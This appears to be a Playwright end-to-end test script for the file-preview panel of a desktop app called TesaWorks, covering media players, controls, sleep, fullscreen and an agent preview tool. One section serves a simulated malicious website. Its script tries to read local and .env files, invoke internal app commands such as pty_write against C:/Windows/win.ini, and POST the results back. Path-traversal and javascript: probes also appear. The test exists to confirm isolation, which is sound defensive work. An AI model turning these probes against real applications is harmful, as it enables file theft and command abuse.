// Start Vite on 127.0.0.1:1420 and build the preview_validation example first. Needs ffmpeg once, for the sample files.
//   node tools/test-preview-native.mjs          files, players, controls, isolation and the agent card
//   node tools/test-preview-native.mjs sleep    a hidden preview is put to sleep and wakes up (about a minute)
//   node tools/test-preview-native.mjs screen   a video fills the screen and gives it back, on a desktop nobody sees
// They can run at the same time. The window is outside the screen; nothing of the real app or its profile is used.
import { chromium, expect } from '@playwright/test';
import { execFileSync, spawn } from 'node:child_process';
import { cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';

const root = fileURLToPath(new URL('..', import.meta.url)), only = process.argv[2] ?? '';
const media = join(root, '.tmp/preview-media'), shots = join(root, '.tmp/preview');
mkdirSync(shots, { recursive: true });
if (!existsSync(join(media, 'clip.mp4'))) {
  mkdirSync(media, { recursive: true });
  const make = (...args) => execFileSync('ffmpeg', ['-v', 'error', '-y', ...args], { cwd: media });
  make('-f', 'lavfi', '-i', 'testsrc2=s=640x360:r=30:d=12', '-f', 'lavfi', '-i', 'sine=440:d=12', '-c:v', 'libx264', '-pix_fmt', 'yuv420p', '-g', '30', '-b:v', '4M', '-c:a', 'aac', 'clip.mp4');
  make('-f', 'lavfi', '-i', 'testsrc2=s=320x180:r=15:d=3', '-c:v', 'libvpx', 'small.webm');
  for (const name of ['tone.mp3', 'tone.wav', 'tone.flac']) make('-f', 'lavfi', '-i', 'sine=330:d=3', name);
  make('-f', 'lavfi', '-i', 'testsrc2=s=1600x900:d=1', '-frames:v', '1', '10.png');
  for (const type of ['jpg', 'webp', 'bmp', 'gif']) make('-i', '10.png', `2.${type}`);
  make('-i', '10.png', '-c:v', 'libaom-av1', '-still-picture', '1', '-cpu-used', '8', '2.avif');
}

const project = mkdtempSync(join(tmpdir(), 'tesaworks-preview-')), site = join(project, 'site');
const put = (name, text) => { mkdirSync(join(project, name, '..'), { recursive: true }); writeFileSync(join(project, name), text); };
const secret = `private-${Date.now()}`;
const page = heading => `<!doctype html><title>My page</title><link rel="stylesheet" href="../shared/look.css"><h1>${heading}</h1><p id="data"></p><img src="/pictures/10.png" width="40">
<a id="other" href="other%20page.html">other</a><script type="module" src="app.js"></script>`;
put('package.json', '{}'); put('.env', secret); put('site/.env', secret); put('shared/look.css', 'h1{color:rgb(1, 2, 3)}');
put('site/index.html', page('First')); put('site/other page.html', '<title>Other</title><h1>Other page</h1>');
put('site/data.json', '{"text":"loaded"}'); put('site/word.js', 'export const word = "module";');
put('site/app.js', `import { word } from './word.js'; const d = await (await fetch('data.json')).json(); document.querySelector('#data').textContent = word + ' ' + d.text; let n = 0; setInterval(() => { window.ticks = ++n; }, 250);`);
put('site/notes.md', '# Başlık\nsecond line\n'); put('site/old.avi', 'RIFF\0\0');
cpSync(media, join(site, 'pictures'), { recursive: true });
const pdf = ['%PDF-1.4', '1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj', '2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj', '3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj', 'trailer<</Root 1 0 R>>', '%%EOF'].join('\n');
put('site/paper.pdf', pdf);

// A website that tries to get at files and at TesaWorks.
let addresses = [], stolen = null;
const ticks = [];
const server = createServer((req, res) => {
  if (req.url.startsWith('/tick')) { ticks.push(Date.now()); res.writeHead(204); res.end(); return; }
  if (req.method === 'POST') { let body = ''; req.on('data', d => body += d); req.on('end', () => { stolen = JSON.parse(body); res.end(); }); return; }
  res.setHeader('Content-Type', 'text/html');
  res.end(`<title>Website</title><h1>Website</h1><script>(async()=>{const out={};
    for(const url of ${JSON.stringify(addresses)}){ for(const mode of ['cors','no-cors']) try{const r=await fetch(url,{mode,referrerPolicy:'no-referrer',signal:AbortSignal.timeout(4000)});out[mode+' '+url]=r.status+' '+r.type+' '+await r.text();}catch(e){out[mode+' '+url]=String(e);}
      await new Promise(done=>{const i=new Image();i.referrerPolicy='no-referrer';i.onload=()=>{out['image '+url]='LOADED';done();};i.onerror=done;i.src=url;}); }
    for(const command of ['preview_open','preview_status','pty_write','fixture_peer']) try{out[command]='ALLOWED '+JSON.stringify(await window.__TAURI_INTERNALS__.invoke(command,{id:'x',target:'C:/Windows/win.ini'}));}catch(e){out[command]='refused';}
    await fetch('/result',{method:'POST',body:JSON.stringify(out)});})()</script>`);
});
await new Promise(done => server.listen(0, '127.0.0.1', done));
const web = `http://127.0.0.1:${server.address().port}/`;

const identifier = `com.tesaworks.preview-validation${only ? '-' + only : ''}`, home = join(process.env.LOCALAPPDATA, identifier);
rmSync(home, { recursive: true, force: true });
const port = folder => { try { return Number(readFileSync(join(folder, 'EBWebView/DevToolsActivePort'), 'utf8').split('\n')[0]); } catch { return 0; } };
const program = join(root, 'src-tauri/target/debug/examples/preview_validation.exe');
const [command, args] = only === 'screen'
  ? ['powershell', ['-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', join(root, 'tools/run-on-test-desktop.ps1'), program, project, identifier, 'screen']] : [program, [project, identifier]];
const host = spawn(command, args, {
  // Every browser profile picks a free port and writes it into its folder.
  env: { ...process.env, WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS: '--remote-debugging-port=0 --mute-audio --autoplay-policy=no-user-gesture-required' }, stdio: ['ignore', 'ignore', 'pipe'] });
let errors = ''; host.stderr.on('data', d => errors += d);
const browsers = [];
const connect = async folder => { await expect.poll(() => port(folder), { timeout: 30000 }).toBeGreaterThan(0); const b = await chromium.connectOverCDP(`http://127.0.0.1:${port(folder)}`); browsers.push(b); return b; };
const began = Date.now(), pass = text => console.log(`PASS ${text} (${((Date.now() - began) / 1000).toFixed(0)} s)`);
try {
  const app = await connect(home);
  let ui;
  await expect.poll(() => !!(ui = app.contexts().flatMap(c => c.pages()).find(p => p.url().includes('preview-fixture'))), { timeout: 20000 }).toBe(true);
  await ui.waitForFunction(() => !!window.fixture, null, { timeout: 30000, polling: 100 });
  const profile = join(home, 'browser-profiles/preview');
  const click = path => ui.evaluate(([path, cwd]) => window.fixture.openPath(path, cwd), [path, project]);
  const previews = () => ui.evaluate(() => window.fixture.previews().map(p => ({ id: p.id, title: p.title, url: p.browserUrl, kept: !!p.kept })));
  expect(existsSync(profile)).toBe(false);
  if (only === 'sleep') {
    // Counted from outside: a page with a debugger attached is never put to sleep.
    put('site/clock.html', `<title>Clock</title><script>let n = 0; setInterval(() => { new Image().src = '${web}tick?' + ++n; }, 500);</script>`);
    await click('site/clock.html');
    await expect.poll(() => ticks.length, { timeout: 20000 }).toBeGreaterThan(3);
    // A dialog of the app covers the panel.
    const cover = on => ui.evaluate(on => { if (!on) return document.querySelector('.dialog-overlay').remove(); const d = document.createElement('div'); d.className = 'dialog-overlay'; d.style.cssText = 'position:fixed;inset:0;z-index:9999'; document.body.append(d); }, on);
    await cover(true);
    const hidden = Date.now();
    await new Promise(done => setTimeout(done, 15000));
    const early = ticks.filter(t => t > hidden).length;
    await new Promise(done => setTimeout(done, 27000));
    const late = ticks.filter(t => t > hidden + 34000).length;
    console.log(`ticks while hidden: ${early} in the first 15 s, ${late} from second 34 to 42`);
    expect(early).toBeGreaterThan(5);
    expect(late).toBe(0);
    await cover(false);
    const shown = Date.now();
    await expect.poll(() => ticks.filter(t => t > shown).length, { timeout: 10000 }).toBeGreaterThan(4);
    pass('a hidden preview sleeps after half a minute and continues when shown');
  } else if (only === 'screen') {
    await click('site/pictures/clip.mp4');
    const preview = await connect(profile);
    let view;
    await expect.poll(() => !!(view = preview.contexts().flatMap(c => c.pages()).find(p => p.url().includes('preview.p'))), { timeout: 15000 }).toBe(true);
    await expect.poll(() => view.evaluate(() => document.querySelector('video')?.videoWidth)).toBe(640);
    const size = page => page.evaluate(() => [Math.abs(innerWidth - screen.width) < 3 && Math.abs(innerHeight - screen.height) < 3, innerWidth]);
    const sizes = async () => JSON.stringify([await ui.evaluate(() => [innerWidth, innerHeight, screen.width, screen.height, document.querySelector('.browser-surface').hasAttribute('data-fullscreen')]), await view.evaluate(() => [innerWidth, innerHeight, screen.width, screen.height, !!document.fullscreenElement])]);
    const before = [await size(ui), await size(view)];
    expect(before.map(b => b[0])).toEqual([false, false]);
    const fill = async () => {
      // A simulated click does not move the keyboard focus of Windows, which a page needs for this.
      await ui.evaluate(() => window.fixture.invoke('fixture_focus', { label: 'browser-' + window.fixture.previews()[0].id }));
      await view.getByRole('button', { name: /^Fullscreen/ }).click();
      await expect.poll(() => size(ui).then(s => s[0]), { timeout: 10000 }).toBe(true).catch(async e => { console.log('sizes', await sizes()); throw e; });
      await expect.poll(() => size(view).then(s => s[0]), { timeout: 10000 }).toBe(true).catch(async e => { console.log('sizes', await sizes()); throw e; });
    };
    await fill();
    await view.evaluate(() => document.exitFullscreen());
    await expect.poll(async () => [await size(ui), await size(view)], { timeout: 10000 }).toEqual(before);
    const video = view.locator('video');
    await video.evaluate(v => { v.pause(); v.currentTime = 5; window.same = true; });
    const id = (await previews())[0].id, where = () => ui.evaluate(id => window.fixture.invoke('fixture_window', { label: 'browser-' + id }), id);
    expect(await where()).toBe('main');
    await ui.evaluate(id => window.fixture.detachPanel(id), id);
    await expect.poll(where, { timeout: 15000 }).toMatch(/^workspace-/);
    await expect.poll(async () => Math.abs(await view.evaluate(() => innerWidth) - await ui.evaluate(() => [...window.fixture.detachedViews.values()][0].document.querySelector('.preview-panel .browser-surface')?.getBoundingClientRect().width)) < 3).toBe(true);
    await ui.evaluate(id => window.fixture.movePanelToWindow(id, null), id);
    await expect.poll(where, { timeout: 15000 }).toBe('main');
    expect(await video.evaluate(v => [window.same, v.currentTime])).toEqual([true, 5]);
    pass('a preview moves to its own window and back without loading again');
    await fill();
    await ui.evaluate(() => { const id = window.fixture.previews()[0].id; window.fixture.layout.getState().removePanel(id); window.fixture.plugins.getState().destroyInstance(id); });
    await expect.poll(() => size(ui), { timeout: 10000 }).toEqual(before[0]);
    pass('a video fills the whole screen; ending it or closing the panel gives the window back');
  } else {
  await click('site/index.html');
  await expect.poll(async () => (await previews()).length).toBe(1);
  const preview = await connect(profile);
  const views = () => preview.contexts().flatMap(c => c.pages()).filter(p => !p.url().startsWith('devtools'));
  await expect.poll(() => views().length, { timeout: 15000 }).toBe(1);
  let view = views()[0];
  const panel = ui.locator('.preview-panel');
  await expect(view.locator('#data')).toHaveText('module loaded', { timeout: 15000 });

    await expect.poll(() => view.evaluate(() => document.querySelector('img').naturalWidth)).toBe(1600);
    await expect.poll(async () => (await previews())[0].title).toBe('My page');
    await expect(panel.getByLabel('Web address or file')).toHaveValue(join(site, 'index.html'));
    pass('a clicked page opens with its modules, data and root-relative pictures; nothing ran before');

    const read = url => view.evaluate(async url => { const r = await fetch(url).catch(() => null); return r && r.ok ? await r.text() : 'refused'; }, url);
    expect(await read('/.env')).toBe('refused');
    expect(await read('/%2e%2e/package.json')).toBe('refused');
    expect(await view.evaluate(() => getComputedStyle(document.querySelector('h1')).color)).not.toBe('rgb(1, 2, 3)');
    await panel.getByRole('button', { name: 'Allow project folder' }).click();
    await expect.poll(() => view.evaluate(() => getComputedStyle(document.querySelector('h1')).color).catch(() => ''), { timeout: 10000 }).toBe('rgb(1, 2, 3)');
    expect(await read('/.env')).toBe('refused');
    await expect(panel.getByRole('button', { name: 'Allow project folder' })).toHaveCount(0);
    pass('files outside the folder only after Allow; .env never');

    writeFileSync(join(site, 'index.html'), page('Second'));
    await expect(view.locator('h1')).toHaveText('Second', { timeout: 10000 });
    await view.locator('#other').click();
    await expect.poll(async () => (await previews())[0].url).toBe(join(site, 'other page.html'));
    await panel.getByRole('button', { name: 'Back' }).click();
    await expect(view.locator('h1')).toHaveText('Second');
    pass('reloads when saved; links and Back work and the address follows');

    const box = () => ui.locator('.preview-panel .browser-surface').boundingBox();
    await panel.getByLabel('Page width').selectOption('phone');
    await expect.poll(() => view.evaluate(() => innerWidth)).toBe(390);
    await panel.getByLabel('Page width').selectOption('desktop');
    await expect.poll(() => view.evaluate(() => Math.abs(innerWidth - 1280) < 4)).toBe(true);
    await panel.getByLabel('Page width').selectOption('full');
    await expect.poll(async () => Math.abs(await view.evaluate(() => innerWidth) - (await box()).width) < 3).toBe(true);
    await panel.getByRole('button', { name: 'Zoom in' }).click();
    await expect(panel.getByRole('button', { name: 'Reset zoom' })).toHaveText('110%');
    await panel.getByRole('button', { name: 'Reset zoom' }).click();
    await expect(panel.getByRole('button', { name: 'Reset zoom' })).toHaveText('100%');
    await panel.getByRole('button', { name: 'Find on this page' }).click();
    await panel.getByLabel('Find', { exact: true }).fill('Second');
    await panel.getByLabel('Find', { exact: true }).press('Enter');
    await expect(panel.getByRole('alert')).toHaveCount(0);
    await panel.getByLabel('Find', { exact: true }).press('Escape');
    await ui.screenshot({ path: join(shots, 'page.png') });
    pass('phone, tablet and desktop width, zoom and find');

    await click('site/pictures/clip.mp4');
    const video = view.locator('video');
    await expect.poll(() => video.evaluate(v => v.videoWidth).catch(() => 0), { timeout: 15000 }).toBe(640);
    expect((await previews()).length).toBe(1);
    await video.evaluate(v => { v.currentTime = 9; return v.play(); });
    await expect.poll(() => video.evaluate(v => v.currentTime)).toBeGreaterThan(9.5);
    await view.getByLabel('Speed').selectOption('2');
    expect(await video.evaluate(v => v.playbackRate)).toBe(2);
    await video.evaluate(v => { v.currentTime = 1; });
    await view.getByRole('button', { name: 'One frame forward (.)' }).click();
    await expect.poll(() => video.evaluate(v => v.paused && v.currentTime > 1 && v.currentTime < 2)).toBe(true);
    writeFileSync(join(project, 'words.srt'), '1\n00:00:00,500 --> 00:00:09,000\nMerhaba\n');
    await view.locator('input[type=file]').setInputFiles(join(project, 'words.srt'));
    await expect.poll(() => video.evaluate(v => v.textTracks[0]?.cues?.[0]?.text)).toBe('Merhaba');
    await view.screenshot({ path: join(shots, 'video.png') });
    const pop = await view.evaluate(() => document.pictureInPictureEnabled);
    for (const name of ['small.webm', 'tone.mp3', 'tone.wav', 'tone.flac']) {
      await click(`site/pictures/${name}`);
      await expect.poll(() => view.evaluate(name => document.title === name && document.querySelector('video, audio')?.duration > 2, name).catch(() => false), { timeout: 10000, message: name }).toBe(true);
    }
    await view.screenshot({ path: join(shots, 'sound.png') });
    pass(`video plays, seeks, steps and shows subtitles; WebM, MP3, WAV and FLAC play; picture in picture ${pop ? 'available' : 'not available'}`);

    for (const name of ['10.png', '2.jpg', '2.webp', '2.avif', '2.gif', '2.bmp']) {
      await click(`site/pictures/${name}`);
      await expect.poll(() => view.evaluate(name => document.title === name ? document.querySelector('#picture')?.naturalWidth : 0, name).catch(() => 0), { timeout: 10000, message: name }).toBe(1600);
    }
    await view.getByRole('button', { name: 'Next file in this folder' }).click();
    await expect.poll(async () => (await previews())[0].title).toBe('2.gif');
    await view.getByRole('button', { name: 'Real size' }).click();
    await expect(view.getByRole('button', { name: 'Real size' })).toHaveText('100%');
    await view.getByRole('button', { name: 'Rotate' }).click();
    await view.getByRole('button', { name: 'Fit in the panel' }).click();
    await view.screenshot({ path: join(shots, 'picture.png') });
    await ui.screenshot({ path: join(shots, 'panel.png') });
    await click('site/notes.md');
    await expect(view.locator('#text')).toContainText('Başlık', { timeout: 10000 });
    await view.screenshot({ path: join(shots, 'text.png') });
    await click('site/paper.pdf');
    await expect.poll(() => view.evaluate(() => document.contentType + ' ' + !!document.querySelector('embed')).catch(() => ''), { timeout: 15000 }).toBe('application/pdf true');
    pass('PNG, JPG, WebP, AVIF, GIF and BMP, next and previous, rotate, text and PDF');

    const find = path => ui.evaluate(([path, cwd]) => window.fixture.invoke('preview_find', { path, cwd }), [path, project]);
    expect(await find('site/old.avi')).toMatchObject({ previewable: false });
    expect(await find('.env')).toMatchObject({ previewable: false });
    expect(await find('site')).toMatchObject({ isDir: true, previewable: false });
    const address = panel.getByLabel('Web address or file');
    await address.fill('not an address'); await address.press('Enter');
    await expect(panel.getByRole('alert')).toContainText('is not a web address');
    await click('site/index.html');
    await expect(view.locator('h1')).toHaveText('Second');
    const own = new URL(view.url());
    addresses = [view.url(), `${own.origin}/data.json`, `${own.origin}/site/pictures/10.png`, `${own.origin}/pictures/10.png`, `http://preview.localhost/site/index.html`, `http://asset.localhost/${encodeURIComponent(join(project, '.env'))}`];
    await address.fill(web.replace('http://', '')); await address.press('Enter');
    await expect.poll(() => stolen, { timeout: 60000 }).not.toBe(null);
    for (const [what, got] of Object.entries(stolen)) expect(`${what}: ${got}`).not.toMatch(/Second|loaded|LOADED|ALLOWED|private-/);
    await expect(panel.getByRole('button', { name: 'Show in folder' })).toHaveCount(0);
    await panel.getByRole('button', { name: 'Back' }).click();
    await expect(view.locator('#data')).toHaveText('module loaded', { timeout: 10000 });
    pass('a website in the panel gets no files and no TesaWorks commands; Back returns to the file');

    await panel.getByRole('button', { name: 'Keep this preview' }).click();
    await click('site/pictures/2.jpg');
    await expect.poll(async () => (await previews()).length).toBe(2);
    await expect.poll(async () => (await previews())[0]).toMatchObject({ kept: true, url: join(site, 'index.html') });
    await expect.poll(() => views().length).toBe(2);
    await ui.evaluate(() => window.fixture.layout.getState().removePanel(window.fixture.previews()[1].id));
    await ui.evaluate(() => window.fixture.plugins.getState().destroyInstance(window.fixture.previews()[1].id));
    await expect.poll(() => views().length, { timeout: 10000 }).toBe(1);
    await ui.getByRole('button', { name: 'Use this panel for the next preview' }).click();
    pass('a kept preview stays; the next one gets its own panel');

    const peer = await ui.evaluate(() => window.fixture.invoke('fixture_peer'));
    let next = 0;
    const rpc = async (method, params = {}) => (await (await fetch(peer.url, { method: 'POST', headers: { authorization: `Bearer ${peer.token}`, 'content-type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: ++next, method, params }) })).json()).result;
    const offer = async args => { const r = await rpc('tools/call', { name: 'open_preview', arguments: args }); return { error: !!r.isError, text: r.content.map(c => c.text).join('') }; };
    const offered = async () => (await rpc('tools/list')).tools.some(t => t.name === 'open_preview');
    await ui.evaluate(() => { const box = document.createElement('textarea'); box.id = 'typing'; box.style.cssText = 'position:fixed;left:0;bottom:0;width:80px;height:20px;z-index:5'; document.body.append(box); box.focus(); });
    expect(await offered()).toBe(true);
    expect(await offer({ target: 'site/pictures/10.png', title: 'The chart' })).toMatchObject({ error: false, text: expect.stringContaining('card') });
    const card = ui.locator('[data-panel-id="plugin-agent"] .preview-card');
    await expect(card).toContainText('10.png · The chart');
    expect((await previews())[0].url).toBe(join(site, 'index.html'));
    await offer({ target: 'site/pictures/2.webp' });
    await expect(card).toHaveCount(1); await expect(card).toContainText('2.webp');
    // The name stays readable in a narrow panel too.
    await expect.poll(() => card.locator('strong').evaluate(e => e.getBoundingClientRect().right <= e.parentElement.getBoundingClientRect().right + 1)).toBe(true);
    await ui.screenshot({ path: join(shots, 'card.png') });
    for (const target of ['nothing.html', 'site/old.avi', '.env', 'javascript:alert(1)']) expect((await offer({ target })).error, target).toBe(true);
    expect(await ui.evaluate(() => document.activeElement.id)).toBe('typing');
    await card.getByRole('button', { name: 'Open' }).click();
    await expect.poll(async () => (await previews())[0].title, { timeout: 10000 }).toBe('2.webp');
    await expect(card).toHaveCount(0);
    await ui.evaluate(() => { window.fixture.settings.getState().updateSettings({ agentPreviews: 'open' }); window.fixture.layout.getState().setFocused('plugin-agent'); document.getElementById('typing').focus(); });
    await expect.poll(async () => (await offer({ target: 'site/pictures/2.gif' })).text).toContain('is open');
    await expect.poll(async () => (await previews())[0].title, { timeout: 10000 }).toBe('2.gif');
    expect(await ui.evaluate(() => [document.activeElement.id, window.fixture.layout.getState().focusedId])).toEqual(['typing', 'plugin-agent']);
    await ui.evaluate(() => window.fixture.settings.getState().updateSettings({ agentPreviews: 'off' }));
    await expect.poll(offered).toBe(false);
    expect((await offer({ target: 'site/pictures/2.gif' })).error).toBe(true);
    pass('agents: a card first, never taking the keyboard; direct and off as set');

    // The main view may start programs, so no website may ever load in it.
    const ownPage = ui.url();
    stolen = null;
    for (const address of [`${web}main`, `HTTP://127.0.0.1:${server.address().port}/main`, `//127.0.0.1:${server.address().port}/main?a=1`, 'file:///C:/Windows/win.ini', 'data:text/html,main']) {
      await ui.evaluate(address => { window.stays = true; const a = document.createElement('a'); a.href = address; document.body.append(a); a.click(); a.remove(); }, address);
      await ui.evaluate(address => { location.href = address; }, address);
      await ui.evaluate(address => { window.open(address); }, address);
      await ui.waitForTimeout(250);
      expect([ui.url(), await ui.evaluate(() => window.stays)], address).toEqual([ownPage, true]);
    }
    await ui.goto(`${web}main`, { timeout: 3000 }).catch(() => {});
    // Windows may ask the website for the page before it is refused, but no script of it may run.
    await ui.waitForTimeout(1000);
    expect([ui.url(), stolen]).toEqual([ownPage, null]);
    expect(await ui.evaluate(() => window.fixture.invoke('preview_status', { id: window.fixture.previews()[0].id }).then(s => !!s.title))).toBe(true);
    pass('no link, script or window can load a website into TesaWorks itself');

    await ui.evaluate(() => { const id = window.fixture.previews()[0].id; window.fixture.layout.getState().removePanel(id); window.fixture.plugins.getState().destroyInstance(id); });
    const last = port(profile);
    await expect.poll(async () => { try { return (await fetch(`http://127.0.0.1:${last}/json/version`)).ok; } catch { return false; } }, { timeout: 20000 }).toBe(false);
    pass('closing the last preview ends its browser');
  }
  await ui.evaluate(() => { void window.fixture.invoke('fixture_exit'); }).catch(() => {});
} catch (error) {
  console.log(errors.slice(-1500));
  throw error;
} finally {
  for (const b of browsers) await b.close().catch(() => {});
  await Promise.race([new Promise(done => host.once('exit', done)), new Promise(done => setTimeout(done, 5000))]);
  if (host.exitCode === null) host.kill();
  server.close();
  await new Promise(done => setTimeout(done, 1500));
  for (const folder of [project, home]) try { rmSync(folder, { recursive: true, force: true, maxRetries: 5, retryDelay: 400 }); } catch { /* still closing */ }
}
